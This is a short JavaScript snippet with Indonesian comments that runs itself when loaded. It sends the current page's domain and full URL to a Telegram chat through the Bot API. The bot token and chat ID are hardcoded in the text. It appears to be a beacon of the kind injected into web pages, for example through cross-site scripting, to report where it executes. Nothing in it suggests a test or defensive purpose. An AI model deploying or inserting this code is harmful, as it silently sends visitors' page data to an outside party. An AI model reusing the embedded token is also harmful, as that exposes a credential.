async function kirimDomainKeTelegram() {
  const BOT_TOKEN = "9055630663:AAFsZyM_oODYNGNfzzKFFxtW6neb12PNkA0";
  const CHAT_ID = "7893111171";

  const domain = document.domain || window.location.hostname;
  const pesan = [
    "🌐 *Info Domain*",
    `• \`document.domain\`: \`${domain}\``,
    `• URL: ${window.location.href}`
  ].join("\n");

  const url = `https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`;

  try {
    const response = await fetch(url, {
      method: "POST",
      headers: {
        "Content-Type": "application/json"
      },
      body: JSON.stringify({
        chat_id: CHAT_ID,
        text: pesan,
        parse_mode: "Markdown"
      })
    });

    const data = await response.json();
    if (!data.ok) {
      throw new Error(data.description || "Gagal mengirim pesan ke Telegram");
    }

    console.log("Berhasil terkirim ke Telegram:", data);
    return data;
  } catch (error) {
    console.error("Gagal mengirim ke Telegram:", error);
  }
}

// Jalankan fungsi
kirimDomainKeTelegram();
